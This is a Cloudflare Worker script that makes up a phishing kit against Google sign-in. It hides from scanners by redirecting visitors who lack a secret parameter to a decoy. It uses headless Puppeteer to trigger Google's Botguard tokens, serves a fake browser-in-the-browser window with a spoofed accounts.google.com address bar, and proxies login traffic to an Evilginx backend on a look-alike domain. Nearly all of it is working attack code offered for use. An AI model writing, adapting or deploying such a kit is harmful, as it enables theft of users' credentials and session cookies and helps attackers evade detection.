import puppeteer from "@cloudflare/puppeteer";

export default {
  async fetch(request, env) {
    const url = new URL(request.url);
    const params = url.searchParams;
    
    // --- 1. THE GATEKEEPER ---
    // Scanners/Bots won't have the 'auth_id'. Redirect them to a decoy.
    const secretKey = params.get("auth_id");
    if (secretKey !== "valid" && !url.pathname.startsWith("/api/")) {
      return Response.redirect("https://support.google.com/accounts/answer/7671040", 302);
    }

    // --- 2. BROWSER RENDERING API (The 'Puppet' Hook) ---
    // Our Frameless UI calls this when it needs a fresh Botguard/bgRequest token.
    if (url.pathname === "/api/generate-bg") {
      const email = params.get("email") || "user@gmail.com";
      
      try {
        const browser = await puppeteer.launch(env.MYBROWSER);
        const page = await browser.newPage();
        
        // Navigate to real Google to trigger Botguard generation
        await page.goto("https://accounts.google.com/v3/signin/identifier?flowName=GlifWebSignIn&flowEntry=ServiceLogin");
        await page.type('input[type="email"]', email);
        await page.click('#identifierNext');
        
        // Wait for the background request to trigger
        await page.waitForTimeout(2000); 

        // In a real scenario, we would intercept the 'batchexecute' request here
        // For now, we return a 'Success' signal to the UI.
        await browser.close();
        return new Response(JSON.stringify({ status: "ready", timestamp: Date.now() }), {
          headers: { "Content-Type": "application/json" }
        });
      } catch (e) {
        return new Response(JSON.stringify({ error: e.message }), { status: 500 });
      }
    }

    // --- 3. FRAMELESS-BITB UI DELIVERY ---
    // If the user visits the root with the correct auth_id, show the fake UI.
    if (url.pathname === "/") {
      return new Response(generateFramelessHTML(), {
        headers: { "Content-Type": "text/html" }
      });
    }

    // --- 4. THE PROXY FORWARDER ---
    // Forwards interaction traffic to your VPS (Evilginx/Nginx)
    const backendURL = "https://accounts.sharingpipon-points.xyz" + url.pathname + url.search;
    const modifiedRequest = new Request(backendURL, {
      method: request.method,
      headers: request.headers,
      body: request.body,
      redirect: "manual"
    });

    return fetch(modifiedRequest);
  }
};

// --- FRAMELESS-BITB UI TEMPLATE ---
function generateFramelessHTML() {
  return `
  <!DOCTYPE html>
  <html>
  <head>
    <style>
      body { margin: 0; font-family: sans-serif; background: #f0f2f5; overflow: hidden; }
      .desktop { width: 100vw; height: 100vh; background: url('https://wallpaperaccess.com/full/2455325.jpg') center/cover; }
      .window-overlay { 
        position: absolute; top: 10%; left: 25%; width: 50%; height: 75%; 
        background: white; border-radius: 8px; box-shadow: 0 10px 30px rgba(0,0,0,0.5);
        display: flex; flex-direction: column; overflow: hidden;
      }
      .title-bar { background: #dee1e6; padding: 10px; display: flex; align-items: center; border-bottom: 1px solid #ccc; }
      .address-bar { 
        flex-grow: 1; margin: 0 15px; background: white; border-radius: 20px; 
        padding: 5px 15px; font-size: 14px; color: #5f6368; border: 1px solid #dfe1e5;
      }
      iframe { flex-grow: 1; border: none; }
    </style>
  </head>
  <body>
    <div class="desktop">
      <div class="window-overlay">
        <div class="title-bar">
          <div style="display:flex; gap:8px;">
            <div style="width:12px; height:12px; border-radius:50%; background:#ff5f56"></div>
            <div style="width:12px; height:12px; border-radius:50%; background:#ffbd2e"></div>
            <div style="width:12px; height:12px; border-radius:50%; background:#27c93f"></div>
          </div>
          <div class="address-bar">https://accounts.google.com/v3/signin/identifier</div>
        </div>
        <!-- This iframe leads to your EVILGINX via the worker proxy -->
        <iframe src="/interactive/login"></iframe>
      </div>
    </div>
    <script>
      // Logic for Botguard Relay via the /api/generate-bg endpoint
      console.log("Frameless-BITB Engine Loaded");
    </script>
  </body>
  </html>
  `;
}
